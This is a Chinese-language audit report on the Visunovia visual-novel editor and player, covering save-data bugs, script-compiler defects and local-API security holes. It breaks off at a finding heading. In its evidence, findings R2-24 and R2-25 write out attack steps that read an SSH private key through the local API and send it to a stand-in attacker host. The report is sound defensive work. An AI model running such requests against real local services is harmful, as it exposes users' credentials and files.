# Visunovia 复审报告（2026-11 第二轮扫描）

> 范围：`Visunovia.Core`、`Visunovia.Player`、`Visunovia.Editor`、`apps/player-desktop`、`apps/editor-desktop`、`scripts/`、`tests/`
> 方法：分层通读 + 运行时探针复现（播放器与 Core 由主审完成）+ 三路独立审计（编辑器后端与插件 / 编辑器前端与状态 / VNS 脚本层与场景图）
> 基线：`node --test tests/*.test.cjs` 263 通过；两处 `vue-tsc --noEmit` 均 0 错误。

本报告只记录**本轮新发现或仍然残留**的问题。上一轮已修复并回归的项（SEC-1…SEC-7、PKG-2/3/6/7、ENG-3/4/5/9/12、N-2/3/4、PLG-A、S-1/S-2、DATA-1/3/4 等）不再重复；末尾「已排除」一节列出本轮重点验证过、确认**不是**漏洞的项，避免下一轮重复投入。

---

## 一、结论摘要

| 维度 | 结果 |
| --- | --- |
| 新增确认问题 | 50 项 = P0 5（已修）+ Critical 1（已修）+ High 4（3 已修 / 1 待修）+ Medium 5 + P2/Low 16 + VNS 层 10（1 已修）+ 功能缺失 9 |
| 本轮已修复 | 28 项 = 5 P0 + 10 P1 + 9 P2 + 3 High + 1 Critical |
| 新增回归测试 | 10 项（`tests/audit-round3-fixes.test.cjs` 9 项 + Origin 白名单新用例），测试总数 263 → 272 |
| 发布阻塞 | P0 已清零；`R2-26`（任意绝对路径读取）建议发行前处理，`R2-50`（会话 token）为加固项 |
| 最高风险 | 脚本→场景工作流不可用（R2-40）；`R2-26` 任意绝对路径读取 |

一句话：**数据安全面的 P0（打包换存档目录、新周目不重置、读档毁自动存档、编辑器自动保存坐标/丢连线、Ctrl+N 覆盖旧场景）已全部修掉**；「本机任意网页 = 编辑器同权」这条链路本轮已整体收口：Origin 白名单（编辑器 + 播放器）、窗口导航白名单、IPC sender 校验三层都补上了。剩下的主要是脚本编译器/反编译器的往返保真缺陷、任意绝对路径读取，以及若干 UI/一致性缺陷。

---

## 二、已修复清单

> 本节 27 项；另有 `R2-49`（脚本打开即显示未保存）在第四节随 VNS 组一起记录，合计已修 28 项。

### R2-01 [P0] 打包重发布后玩家存档与解锁「全部消失」

**位置**：`apps/player-desktop/lib/vnpkg.cjs:302`（原 `packageId: crypto.randomUUID()`）、`apps/player-desktop/lib/source.cjs:155`

**证据**：同一项目连续打包两次：

```
packageId #1: 2f9c3fb1-610f-4aa1-9511-94cb9eb0e369
packageId #2: 5b9004ff-506e-4a1c-afd1-9a3fb23d096e
```

存档目录是 `userData/<packageId>`，所以每发一次补丁就换一个目录：玩家看到的是一夜之间「存档没了、画廊解锁重置」。这也让上一轮做的存档 schema 迁移（S-2）失去意义——迁移只在同一个目录内生效。

**修复**：新增 `readOrCreatePackageId()`（`vnpkg.cjs:217`）——项目内 `Settings/Editor/PackageId.txt` 保存稳定 id（`Settings` 不进包体，`player-package` 测试已验证），打包、开发模式、重打包复用同一个值；若项目自带 `manifest.json`，包内 id 与 CLI 返回值对齐。

**注意（升级影响）**：已经发出去的旧包，其 id 是随机生成的；升级到本版本后第一次重新打包会生成新的稳定 id，**旧存档不会自动跟着过来**。迁移办法：把 `%APPDATA%/VisunoviaPlayer/<旧packageId>/` 下的 `*.sav.json` 与 `persistent.json` 复制到新目录。发行说明里应写明这一条。

**测试**：`BUG-PKGID-1`。

### R2-02 [P0] 「开始游戏」不重置本周目状态，二周目带着一周目的变量进门

**位置**：`Visunovia.Player/src/runtime/gameSession.ts:149`；`Visunovia.Core/src/runtime.mjs:105`

**证据**：`startGame()` 旧实现只做 `game.screen='stage'` 然后 `runScene(entry)`，复用同一个 `GameRuntime`。`returnToTitle()` 也不清状态，于是：

- 变量（`trust`、旗标、路线）跨周目保留；
- 立绘槽位、背景、历史记录残留；
- `rollbackLog` 没清，新一局还能回退到上一局的节点快照。

**修复**：`GameRuntime.reset()` 回到构造时的初始变量并清空 `history`/`characterSlots`/`currentBackground`，**persistent 故意保留**（跨周目解锁）。`startGame()` 依次 abort 旧 runner、重置对话框/选项/回退栈/runtime/音频/舞台状态；`returnToTitle()` 也清空回退栈。

**测试**：`BUG-NG-1`。

### R2-03 [P0] 读档/回退会把自动存档改写成「场景开头」

**位置**：`gameSession.ts:372`

**证据**：`runScene()` 进入场景即 `void this.autosave()`（S-1，Ren'Py 语义）。`resumeFromSnapshot()`（读档、回退）也走 `runScene`，于是玩家读一次手动档、或回退一句台词，自动存档槽就被写成当前场景开头——「继续游戏」再也回不到真正的最新进度。

**修复**：`runScene(sceneId, { startNodeId, autosave })`，读档/回退传 `autosave:false`；自然切场景与开新游戏仍然自动存档。

### R2-04 [P0] 编辑器自动保存写「编辑器坐标」且丢 `nextNodeUuids`

**位置**：`Visunovia.Editor/src/stores/useNodeGraphStore.ts:134`（原 `position: node.position`）

**证据**：手动保存走 `useNodeOperations.serializeEditorGraph()`：`position = editorToBlueprintPosition()`（y 减去画布高度的一半），并写 `nextNodeUuids`。自动保存自己拼了一份 payload，用原始 `node.position` 且没有 `nextNodeUuids`。结果：

- 自动保存一次、重开场景，整张图向下漂移约半个画布高度，且每个会话累计；
- 自动保存后流程连线（`nextNodeUuids`）从场景文件里消失。

**修复**：`performAutoSave()` 改为复用 `serializeEditorGraph()`（导出为模块级函数），两条保存路径从此只有一个真相源。

### R2-05 [P0] Ctrl+N 新建后仍绑定旧场景，自动保存把新空图写回旧场景文件

**位置**：`Visunovia.Editor/src/composables/useShortcuts.ts:462`

**证据**：`handleNew()` 只 `deserializeGraph({nodes:[],connections:[]})`，没有清 `currentSceneId`。自动保存的条件是 `isDirty && currentSceneId`，空图守卫只在「节点数为 0 且本会话见过非空场景」时生效；新建后随手加一个节点，30 秒内就会把这张 1 节点图 PUT 到旧场景 id 上，覆盖 `chapter_01.lor`。

**修复**：新建时清 `currentSceneId`、`markClean()`、`currentFileName='Untitled'`；菜单「文件 → 新建」（`MenuBar.vue:250`）也补上同样的复位与未保存确认，并重置撤销基线（旧实现还会让 Ctrl+Z 把上一个项目的节点搬进新文档）。

### R2-06 [P1] `scriptRef` 可绕过脚本安全扫描器

**位置**：`apps/player-desktop/lib/vnpkg.cjs:105`、`apps/player-desktop/lib/source.cjs:250`

**证据**：打包与加载只扫描 `Assets/CustomScripts/*`、主题 JS 与场景内联 `data.code`。而运行时 `hydrateCustomScripts()` 会读取节点 `scriptRef` 指向的**任意路径**并执行。探针：把危险脚本放在 `Assets/evil/x.actelia`，节点 `scriptRef` 指过去——

```
pack OK (scanner bypassed) id= 6636e482-...
load OK; hydrated code present: true
```

即「加密容器里的恶意脚本」这条防线可以被目录选择绕开。播放器渲染进程是 sandbox 的，逃逸不到 Node，但脚本仍可调用同源 `/api/player/*`（清存档、读全部资源），因此这是**控制绕过**而非单纯的静态检查瑕疵。

**修复**：新增 `customScriptCandidates()`，按运行时的解析顺序（精确路径 → 换 `.actelia/.js/.csx`）列出候选，打包端与加载端都扫描**第一个真实存在的候选**（就是运行时将执行的那份），并带 `break` 保持语义一致。

**测试**：`SEC-4(补)`。

### R2-07 [P1] 存档非原子写；持久值并发合并互相覆盖

**位置**：`apps/player-desktop/lib/contentServer.cjs:360`、`:334`

**证据**：`SaveStore.write()` 直接 `writeFile`：写到一半崩溃/被杀 → 半截 JSON，`list()` 跳过、`read()` 500，而原存档已被覆盖。`PersistentStore.merge()` 是 read-modify-write，两个并发 merge 都读到旧值，后写的覆盖前一个的解锁。

**修复**：`writeJsonAtomic()`（同目录临时文件 + rename）；`merge()` 串行化到 `writeQueue`（单次失败不阻塞后续）。

**测试**：`BUG-SAVE-ATOMIC-1`、`BUG-PERSIST-2`。

### R2-08 [P1] 持久值写盘失败时静默丢更新

**位置**：`Visunovia.Player/src/services/persistence.ts:37`

**证据**：`flush()` 先把 `pending` 清空再请求；失败只 `console.warn` 后返回 `{}`——「画廊解锁」只在内存里，关窗口即永久丢失。

**修复**：失败时把本次更新并回 `pending` 并排一次延迟重试。

### R2-09 [P1] 条件表达式里的字符串字面量无法包含 `-` `+` 空格 等

**位置**：`Visunovia.Core/src/expression.mjs:12`

**证据**：

```
route == "chapter-1" => ERROR: 条件表达式中出现无法识别的记号: "chapter
name == "a b"        => ERROR: 条件表达式中出现无法识别的记号: "a
```

旧的 token 正则没有把引号字符串当成一个整体，`"chapter-1"` 会被拆成 `"chapter` / `-` / `1"`。调用方（分支节点、选项可用性）把解析失败当 false / 不可用处理，作者只会看到「这条条件不生效」，很难查。

**修复**：token 正则加入完整字符串分支并支持 `\"` 转义；`extractIdentifiers()` 先剥掉字符串再匹配标识符（否则 `"chapter-1"` 会被误判为读取了变量 `chapter`）。

**测试**：`BUG-EXP-1`。

### R2-10 [P1] 随机节点权重写 0 仍会被抽中

**位置**：`Visunovia.Core/src/runtime.mjs:387`

**证据**：`Math.max(0, numeric(weight) || 1)` —— `0 || 1` 得 1。探针（`weight_1=0, weight_2=100`，2000 次）：`{ execOut_2: 1992, execOut_1: 8 }`。作者用 0 关掉一条分支是常见做法，实际关不掉。

**修复**：只有「未填写」才默认 1，显式 0 就是 0；全 0 时退化为均匀随机（而不是永远落到最后一条）。

**测试**：`BUG-RND-1`（两项）。

### R2-11 [P1] 影片事件没有失败路径，媒体缺失时永久挂起

**位置**：`Visunovia.Player/src/components/StageView.vue:23`

**证据**：`<video>` 只有 `@ended`，`playMovie` 的 Promise 只在 `ended`/跳过时 resolve。文件缺失、编解码不支持、路径写错时视频永不结束，场景卡死且没有提示（`@error` 事件没人接）。

**修复**：补 `@error="gameClient.finishMovie()"`。

### R2-12 [P1] 「等待输入」限时模式下点「继续」没反应，超时后推进槽位不恢复

**位置**：`gameSession.ts:517`

**证据**：旧实现里 `timeoutSeconds > 0` 分支直接 `setTimeout(finish)` 然后 return，既不接管对话框的 `advance` 槽位，也不清理定时器。玩家点「继续」→ `advance()` 落到空 resolver → 毫无反应，只能干等到超时；且超时后槽位也没还给原来的处理函数。

**修复**：统一接管槽位、`finished` 去重、超时与点击两条路径都会清定时器并恢复原处理函数。

### R2-13 [P1] 按住 Ctrl 会高频开关「跳过」

**位置**：`Visunovia.Player/src/App.vue:98`

**证据**：`keydown` 的 `event.repeat` 没判断，按住 Ctrl 时浏览器持续发 repeat 事件，每次切换一次 `toggleSkip()`。

**修复**：`if (event.key === 'Control' && !event.repeat && game.screen === 'stage')`。

### R2-14 [P1] 删除存档没有二次确认

**位置**：`Visunovia.Player/src/components/SaveLoadScreen.vue:31`

**证据**：删除按钮直接 `remove(slot)`，一次误点就没了，且不可恢复。

**修复**：第一次点击进入「确认删除？」（5 秒无操作自动取消），第二次才执行。

### R2-15 [P1] 播放器端口被占用时「点了没反应」

**位置**：`apps/player-desktop/main.cjs:226`

**证据**：`startGui` 固定 `port: 32524`，`createPlayerServer` 在 `EADDRINUSE` 时 reject，而 `app.whenReady().then(...)` 没有 catch —— 进程活着、没有窗口、没有错误提示，单实例锁还被占着。

**修复**：固定端口失败时退到临时端口（`port: 0`），其余异常弹 `showErrorBox` 后退出。

### R2-16 [P2] `GET /api/project/scenes` 会「修复」并覆盖任意 `.lor`

**位置**：`apps/editor-desktop/backend.cjs:1323`

**证据**：旧实现走 `readProjectScenes()`，其中任何不是合法 JSON 的 `.lor` 都会被 `rename` 成 `.backup` 并写入空场景。而这条路由只需要「场景文件名列表」。结果是：一个 GET（甚至 `<img src>` 都能触发，因为无 Origin 请求被放行）成了任意目录的数据摧毁原语；正常项目里非 JSON 的旧格式 `.lor` 也会在打开项目面板时被清空。

**修复**：列表改走只读的 `listProjectSceneFiles()`（`readdir` + 过滤），不再读内容、不再修复。

### R2-17 [P2] `UuidRegistry.json` 不是数组时，整个项目再也存不了盘

**位置**：`backend.cjs:471`

**证据**：`state.uuidRegistry = JSON.parse(...)` 原样赋值；之后每次保存场景都会走 `upsertUuidEntries()` 里的 `(state.uuidRegistry || []).map(...)`，对象没有 `.map` → 抛错 → 保存失败。

**修复**：非数组时警告并重置为空表；元素级过滤掉没有字符串 `uuid` 的脏数据。

### R2-18 [P2] 打开损坏项目会丢掉上一个项目的内存状态

**位置**：`backend.cjs:1136`

**证据**：`loadProject()` 先 `sceneGraphs.clear()`、覆盖 `currentProject`，然后才解析 `UuidRegistry` 与各 `.scenegraph.json`；任一 JSON 损坏就抛错，此时旧项目状态已没了，`currentProject` 指向半加载的新项目。另外单个场景图损坏会让整个项目打不开。

**修复**：切换前备份旧状态，失败时完整回滚（图、项目、注册表、`LastProjectPath`、扩展宿主）；单个场景图解析失败时回退到 `.lor` 并保留警告，不再中断整次加载。

### R2-19 [P2] 目录树递归跟随 junction，无深度/节点上限

**位置**：`backend.cjs:1070`

**证据**：`buildFolderTree()` 用 `fs.stat`（跟随链接）且无上限。Windows 上 `C:\Users\<u>\Application Data` 是指向自身的 junction，递归永不终止，主进程内存被吃光；任何 `GET /project/folder-tree?projectPath=C:\` 都能触发。

**修复**：`lstat` + 跳过符号链接/junction，深度上限 32、总节点上限 20000，超出标 `truncated`。

### R2-20 [P2] VNPKG entry 偏移字段未校验

**位置**：`vnpkg.cjs:514`

**证据**：`blobStart = payloadOffset + Number(entry.o)`，只校验了长度 `s` 与文件大小。`o = NaN` 时两个范围比较都是 `false`，异常值被直接送进 `fs.read`（DoS）；负数同理。entries 表虽然经过认证，但认证的是「打包者」，威胁模型包含恶意打包工具。

**修复**：要求 `Number.isInteger(o) && o >= 0`，否则 `EBADENTRY`。

### R2-21 [P2] 工具栏撤销把图标记成「已保存」，自动保存因此跳过

**位置**：`Visunovia.Editor/src/components/layout/Toolbar.vue:227`

**证据**：`deserializeGraph(...)` 默认 `markSaved: true`，撤销后 `isDirty=false`：`[*]` 标记消失、自动保存跳过，撤销结果不会被写盘，关窗口就丢。键盘撤销/菜单撤销都传了 `{markSaved:false}`，只有工具栏漏了。

**修复**：工具栏撤销/重做传 `{ markSaved: false }`。

### R2-22 [P2] 场景加载的竞态守卫每个实例一份，双场景并发加载产出「混合图」

**位置**：`Visunovia.Editor/src/composables/useNodeOperations.ts:425`

**证据**：`let loadGeneration = 0` 写在 `useNodeOperations()` 工厂内部，而 Toolbar、场景管理器、快捷键、编辑器 store 各自 new 一份。两个组件同时加载不同场景时互相看不见对方的代数，`deserializeToEditor` 在多个 `await setTimeout` 点交错，后完成的 `clearEditorGraph` 清掉先完成的节点。另外 `isLoadingScene` 会被先完成的那次提前置回 false，自动保存可能在第二次加载中途恢复。

**修复**：计数器提升到模块级（全局唯一）。

### R2-23 [P2] 打包端 `manifest.json` 与返回值 id 不一致

**位置**：`vnpkg.cjs`（`packProject`）

**证据**：项目自带 `manifest.json` 时加载端以包内文件为准，但 CLI 返回的是新生成的 manifest，`packageId` 与包内实际值不同，导致「按 CLI 输出找存档目录」找不到。

**修复**：存在内嵌 `manifest.json` 时以其 `packageId` 覆盖返回的 manifest。

### R2-24 [High] 编辑器窗口可被导航到「API 服务器 origin」，项目内容借此取得 preload 权限

**位置**：`apps/editor-desktop/main.cjs:227`（`editorOwnOrigins()` 曾把 `frontendServer.url` 加入白名单）

**证据链**：

1. 编辑器只有一个本地服务器（默认 `127.0.0.1:32523`），它**同时**提供 API 与 `/resources/<项目内文件>`；
2. `frontendServer.url`（即该 origin）被加入 `editorOwnOrigins()`，而 `will-navigate` 对「自有 origin」直接放行（`main.cjs:256`）；
3. 项目内容可以构造出指向该 origin 的链接：`PreviewPopup.vue:113` 用 `v-html` 渲染对话文本，清洗规则（`:331`）允许 `<a href>`；
4. 作者在预览里点一下这条链接 → 主窗口导航到 `http://127.0.0.1:32523/resources/Assets/x.html` → 该页面运行在**已安装 `preload.cjs` 的 BrowserWindow** 里 → `window.visunoviaDesktop.request({url:'/project/file-content',params:{path:'C:/Users/u/.ssh/id_ed25519'}})`，再 `location='https://attacker/?'+data` 外带。

**修复**：`editorOwnOrigins()` 不再包含 API 服务器 origin（只保留 `visunovia://app` 与 Vite 开发端口 32423）。窗口本来就只 `loadURL` 这两个入口，正常导航不受影响；指向 API 的链接会走 `openExternalIfHttp()` 交给系统浏览器。

**未覆盖**：这只堵住了「主 frame 导航」；R2-27（IPC sender 校验）仍未解决。

### R2-25 [Critical] 编辑器本地 API 把任意回环 Origin 当作可信并回显 ACAO（已修复）

**位置**：`apps/editor-desktop/server.cjs:194-226`（旧 `validateLocalRequest`）

**证据**：旧实现只要 `Origin` 的 hostname 是回环地址就放行，并 `Access-Control-Allow-Origin: <该 Origin>` 回显。于是本机任意网页（Vite、Jupyter、另一个 dev server、`python -m http.server`）都与编辑器同权：`fetch('http://127.0.0.1:32523/api/project/file-content?path=C:/Users/u/.ssh/id_ed25519')` 能直接读走私钥——同源策略被服务器自己解除了。

**修复**：引入显式 Origin 白名单（`buildOriginAllowlist()`）：

- 打包态页面 `visunovia://app`（自定义协议是 standard scheme，Origin 就是它，Node 的 `URL.origin` 会退化成 `null`，所以用 `normalizeOriginHeader()` 单独拼）；
- 本服务器自身 origin（`127.0.0.1:<实际端口>` / `localhost:<实际端口>`，`port: 0` 时在 listen 回调里补齐）；
- 显式传入的开发服务器 origin（`main.cjs` 传 32423，并支持 `VISUNOVIA_ALLOWED_ORIGINS` 逗号分隔覆盖）。

不在白名单 → 403 `Forbidden: untrusted Origin`，且**不返回任何 ACAO**；`Origin: null`（opaque origin）与非法 Origin 同样 403；无 Origin 的非浏览器调用（curl/MCP/测试）保持可用。白名单在 listen 前为空，期间到达的带 Origin 请求一律 fail closed。

**验证**：`tests/editor-security-selfheal.test.cjs` 现覆盖 7 种 Origin（自有 / localhost 别名 / 显式开发源 / 另一个回环端口 / 公网 / `null` / `visunovia://app`）。

### R2-28 [High] 播放器内容服务器同样信任任意回环 Origin（已修复）

**位置**：`apps/player-desktop/lib/contentServer.cjs:121-140`

**证据**：`validateLocalRequest()` 对任何回环 Origin 回显 ACAO，而 `/api/player/saves/*`、`/api/player/persistent` 没有额外凭据；端口固定 32524 且可探测（`/api/player/health`）。本机任意网页都可以读写玩家存档、清空持久解锁（画廊/成就）。

**修复**：同一套白名单机制，但播放器更严格——它只用 http 加载自己的页面、没有自定义协议，所以白名单里**只有** `http://127.0.0.1:<实际端口>` 与 `http://localhost:<实际端口>`（端口在内核分配后补齐）。其余一律 403，且不回显 ACAO。

**验证**：`tests/audit-round3-fixes.test.cjs` 的 `R2-28` 用例（自有 origin 200、相邻回环端口 403、公网 403、`null` 403、无 Origin 200）。

### R2-27 [High] IPC handler 没有 sender 校验（已修复）

**位置**：`apps/editor-desktop/main.cjs`

**证据**：旧实现 18 个 `ipcMain.handle` 只用 `BrowserWindow.fromWebContents(event.sender)` 取窗口，从不判断「这个 sender 是否允许调用」；`console:append` 更是 `ipcMain.on` 直通。而 `preload.cjs` 把整条后端路由暴露给页面，`setWindowOpenHandler` 又给自有 origin 的弹窗同样挂上 preload——于是一旦有内容能把窗口导航到非自有 origin，或把页面塞进 iframe/webview，就拿到完整后端能力（任意读、`/system/quit`）。

**修复**：新增 `isTrustedIpcSender(event)` + `handleIpc()` 包装器，18 个 handler 全部改走它，`console:append` 也加了守卫。判定条件三条：

1. 调用方必须是 `visunovia://app` 或开发端口 32423 上的页面（复用 `isOwnEditorUrl`）；
2. 必须是**主 frame**（`event.senderFrame === contents.mainFrame`），iframe 里的脚本一律拒绝；
3. 不能是 `webview` 类型，且 sender 未销毁。

不满足则抛出 `IPC request rejected (<channel>): untrusted sender` 并打警告日志。

**验证**：`node --check` 通过；全仓已确认没有 `<iframe>` / `<webview>` 用法，且所有窗口（主窗口、欢迎页、文件浏览器、偏好设置、舞台/面板弹窗）都只加载上述两种入口，因此不会误伤现有功能。**未做 Electron 端到端验证**（本机无 GUI 测试环境），这是本轮唯一「靠代码审查 + 结构保证」而非自动化验证的修复。

---

## 三、未修复（按优先级，建议下一轮处理）

### R2-50 [Medium] 本地 API 仍无会话 token：信任边界是「同源页面 / 非浏览器进程」

**位置**：`apps/editor-desktop/server.cjs`（全部路由）、`apps/player-desktop/lib/contentServer.cjs`

**证据**：Origin 白名单（R2-25 / R2-28）挡住了**浏览器跨站**，但：

- 本机上任何**非浏览器**进程仍可直连 `127.0.0.1:32523` 调用全部接口（无 Origin 即放行）——这类进程本来就能直接读文件，新增风险有限，但 `/system/quit`、`/plugins/enable` 这类「遇到就烦」的接口没有门槛；
- 播放器端口固定 32524、编辑器固定 32523，任意本机进程都能探测到；
- 编辑器打包态页面走 IPC 而非 HTTP，所以 token 主要保护「浏览器调试/开发态」这条路径。

**建议**：主进程启动时生成 per-session token，经 `preload.cjs` 暴露给页面、并在 HTTP 层校验 `X-Visunovia-Token`（无 token 的请求只允许 `/mcp` 与只读健康检查）。优先级低于 R2-27——因为 R2-27 解决的是「谁的页面能调」，范围更大。

### R2-26 [High] `assertSafePath()` 是字符黑名单，绝对路径直接放行

**位置**：`backend.cjs:529`

**证据**：函数只拒绝 `..`、`|`、NUL 与双编码，然后 `path.resolve()` 返回——`path.resolve('C:\\Users\\u\\.ssh\\id_rsa')` 原样通过。它被 `GET /api/project/scene`、`/api/project/file-content`、`/FileBrowser/*`、`/project/folder-tree` 复用。文件浏览器确实需要绝对路径，但同一套检查被「项目内资源」接口复用后，「项目资源只能读项目内」的约束就形同虚设。`/project/scene` 还没有大小上限，读一个几 GB 文件就是 OOM。

**建议**：拆成两个函数——`assertSafeUserPath()`（文件浏览器用，仅做 NUL/保留名/存在性检查）与 `assertInsideProject(projectRoot, relative)`（项目资源用，`path.relative` 后必须不以 `..` 开头）。同时给 `/project/scene` 加 `MAX_SCENE_BYTES`。

### R2-29 [Medium] 视频 Range 请求每次都解密整个条目

**位置**：`vnpkg.cjs`（`readRange`）、`source.cjs`（`PackageSource.readAssetRange`）

**证据**：AES-GCM 是整段认证，`readRange` 为取 64 KB 先把整条解密（上限 512 MB 明文 / 2 GB 密文）。视频拖动进度条时每帧一次 Range 请求 → 持续时间线性 CPU/内存开销，多个并发请求还能叠加。功能正确，体验与内存风险都在。

**建议**：对媒体条目按固定块（如 4 MB）独立加密，entries 表记录块表；或在播放器侧一次性解密到临时文件后让 Chromium 直接读文件。

### R2-30 [Medium] headless 过图只走第一个选项，自检覆盖率虚高

**位置**：`apps/player-desktop/lib/headlessWorker.cjs`

**证据**：`showChoices()` 恒定返回 `options[0].index`。`--headless-run` 报告 `ok:true` 只能证明「第一条路径」可跑通，分支后的场景可能根本没被执行过；`--selftest` 的静态校验也不覆盖分支可达性。

**建议**：对每个 ChoiceNode 做一次 DFS（每个选项各跑一遍，带深度/步数上限），报告「已覆盖 N/M 条分支」。

### R2-31 [Medium] 插件/扩展的「启用需用户确认」可被无鉴权 API 绕过

**位置**：`backend.cjs`（`/plugins/install`、`/plugins/enable`、`/editor-extensions/enable`）

**证据**：`/plugins/enable` 直接采信 `acceptPermissions === true`。任何本机页面（R2-25）都能「安装项目内附带的插件 → 带 acceptPermissions 启用」，跳过 PLG-6 的「启用时必须让用户确认权限」流程。沙箱本身没被突破（vm 无宿主对象、hostcall 有权限表），所以影响是执行作者代码 + 场景写入，不是逃逸。

**建议**：`enable` 的 `acceptPermissions` 只接受来自受信渲染进程的调用（R2-27），或要求主进程弹确认框。

### R2-32 [Low] 项目 `Editor/` 扩展的自动运行按「路径」记忆，不按内容

**位置**：`apps/editor-desktop/lib/extensions/editorExtensions.cjs:50`

**证据**：`projectKey = sha256(path.resolve(projectPath)).slice(0,20)`，`setProject()` 会把该路径下持久化的扩展 id 全部重新启用。把新项目解压到旧路径、或更新项目里的扩展脚本，都会在没有任何复核的情况下自动执行。

**建议**：启用记录里同时保存入口文件 SHA-256，内容变化则回到「未启用，待确认」。

### R2-33 [Low] 项目设置页只保存项目名，其余设置全部丢弃

**位置**：`Visunovia.Editor/src/pages/ProjectSettingsPage.vue:182`

**证据**：保存时只发 `{projectName}`，加载时只读 `projectName`；分辨率、BGM/语音音量、循环、语言、主题这些控件既不读也不写，但按钮照样提示「设置已保存」。

### R2-34 [Low] 自动保存设置重启后不生效，改间隔要重启

**位置**：`useNodeGraphStore.ts:42`、`AppLayout.vue:559`

**证据**：`autoSaveEnabled` 默认 `true`、`autoSaveInterval` 默认 30000，只有偏好设置窗口打开并保存时通过 `postMessage` 下发一次；重启后回到默认值（设了「关闭自动保存」的用户依然每 30 秒写盘）。`setAutoSave()` 里 `startAutoSaveTimer()` 在已有定时器时直接 return，新间隔要等重载才生效。

### R2-35 [Low] 外部修改对话框：无 catch、可能误报、弹窗期间快捷键仍生效

**位置**：`Visunovia.Editor/src/components/layout/AppLayout.vue:651`

**证据**：`checkForExternalSceneChange()` 只有 `try/finally` 没有 `catch`，轮询/聚焦/MCP 回调都是 `void` 调用 → 网络错误变成 unhandled rejection；保存后基线刷新是异步的，轮询落在 PUT 与刷新之间会误报「文件被外部修改」，选「加载」就丢掉内存里的编辑；`loadExternalSceneVersion()` 在 `@click` 里抛错没人接，`externalSceneChange` 永不清空，遮罩卡死。遮罩是 `role="alertdialog"`，而快捷键守卫只匹配 `[role="dialog"][aria-modal="true"]`，所以 Delete/Ctrl+Z 仍会作用到后面的图上。

### R2-36 [Low] i18n：菜单/面板把中文当 key 传给 `t()`，永远翻译不出来

**位置**：`Visunovia.Editor/src/components/layout/MenuBar.vue:133`、`ProjectPanel.vue:4`、`Toolbar.vue:13`

**证据**：`labelKey: '场景管理'` 这类写法，`tSync()` 查不到就原样返回 key，英文界面永远显示中文；若干图标按钮只有 `title` 没有 `aria-label`。

### R2-37 [Low] 损坏存档：列表里消失，读取时 500，没有修复入口

**位置**：`contentServer.cjs`（`SaveStore.list/read`）

**证据**：`list()` 静默跳过解析失败的文件，`read()` 抛错 → 界面显示「读档失败」。玩家看到的是「存档不见了」且没有任何自助恢复手段。

### R2-38 [Low] 资源导入：一个 `relativePath` 套用到所有文件、写入非原子

**位置**：`backend.cjs`（`importProjectAsset` 一带）

**证据**：multipart 的 `fields.relativePath` 对请求里每个文件生效，`path.basename` 丢掉子目录；逐个 `writeFile`，中途重名冲突返回 409 时前面的文件已落盘，没有回滚。

### R2-39 [Low] 空 body 的 `PUT /scenegraphs/:id` 会把场景清空

**位置**：`backend.cjs`（`/scenegraphs/:id` 路由）

**证据**：`normalizeSceneGraph(undefined)` → 0 节点图 → 覆盖 `.scenegraph.json` 与 `.lor`。有 `.backup-<时间戳>` 兜底，但一次空请求就足以让场景「消失」。

---

## 四、脚本编辑器与场景图（VNS 层）

这一组由独立审计针对 `vnsCompile.mjs` / `vnsDecompile.mjs` / `sceneLint.mjs` / `ScriptEditorPanel.vue` 得出，全部用真实模块复现过（`node --input-type=module -e`）。

### R2-40 [P1] 「导出为场景」调用了一条不存在的路由，功能永远失败

**位置**：`Visunovia.Editor/src/components/panels/ScriptEditorPanel.vue:502`、`src/api/index.ts:208`、`apps/editor-desktop/backend.cjs:1973`（只有 `GET /scenegraphs/list`、`GET /scenegraphs/:id`、`PUT /scenegraphs/:id`）

**证据**：按钮 → `POST /scenegraphs` → 落到 `backend.cjs:2080` 的 `apiError('…not implemented for POST /scenegraphs', 501)`；provider 对 ≥400 直接抛（`backendProvider.ts:82`），面板显示英文「not implemented」。`ScriptEditorPanel.vue:503` 的 `createdOk` 分支是永不可达的死逻辑。

**影响**：脚本→场景这条主工作流是死的，作者只能手动搭图。

### R2-41 [P1] 反编译「各分支汇合」的选择结构会重复汇合后的整段内容

**位置**：`vnsDecompile.mjs:452`（每臂打一个标签）、`:528`（标签体重新遍历时 `stop=null`，没有汇合屏障；`如果` 分支走的是带 `stopSet` 的路径）

**证据**：`Start→Choice(2)`，两臂分别到 `A1`/`B1` 后都汇合到 `LabelNode「汇合」→ End`。输出在 `结束选择` 之后有一份 `标记 汇合 / 旁白: after / 结束游戏`，两个臂标签体里**又各有一份**。重新编译得到 2 处 `duplicate-label` 错误，`旁白: after` 有 3 个定义。

**影响**：一个很常见的收敛型蓝图导入后立刻「报错」，试跑/导出被拦；汇合后的内容按分支份数复制。

### R2-42 [P1] 反编译静默丢弃语音、本地化键与对话附带角色控制

**位置**：`vnsDecompile.mjs:160-182`（只读 `text` / `speakerSlot` / `speakerEmotion` / `unmanagedCharacter`）

**证据**：`DialogueNode{text:'你好', speakerSlot:'1', voiceCount:2, voice1:'a.ogg', voice2:'b.ogg', textKey:'line_001', speakerKey:'spk_001', characterControls:[…]}` → 输出 `角色1: 你好`，`diagnostics: []`。

**影响**：5 个语音槽、本地化键、对话内立绘/表情控制全部无声丢失，与该模块「绝不静默丢内容」的承诺相反；编造出的 `角色1` 还会在回编译时真实改变说话人。

### R2-43 [P1] `hasContent` 只覆盖 5/16 种指令 → 误报 empty-script，并生成双 EndNode + 同端口两条边

**位置**：`vnsCompile.mjs:127`（仅在 `:139` 对话、`:182` 背景、`:187` BGM、`:291` 如果、`:329` 选择处置位）、`:398-402`（无条件追加 EndNode 并 `connect(start,'execOut',end)`）

**证据**：`音效 a.mp3`、`立绘 爱丽丝 左`、`音效 a.mp3\n结束游戏`、`变量 好感 = 1\n结束游戏` 全部报 `empty-script`；图里出现 2 个 EndNode，`startOut: ['vns-2','vns-4']`。

**影响**：用了音效/语音/视频/立绘/退场/震动/黑场/变量/等待/标记/跳转/结束的脚本被误判为空；多余 Start 出口只靠数组顺序才没抢走流程。

### R2-44 [P1] lint 与 `validateSceneGraph` 都不检查「同一出口端口多条边」

**位置**：`sceneLint.mjs:146-165`（只查缺失端口）、`graph.mjs:134-141`（只查 `outs.length === 0`）

**证据**：`Start.execOut→d1` 与 `→d2` 并存、两者都到 End：`lintProject → []`、`validateSceneGraph → []`；运行时 `runtime.mjs:109` 的 `edges.find(port==='execOut')` 只走 d1，d2 永不执行。R2-43 生成的正是这个形状——编译器自己的产物能通过全部检查。

### R2-45 [P2] 合法的 `controlOut` 被报成硬 `dead-end`（假阳性）

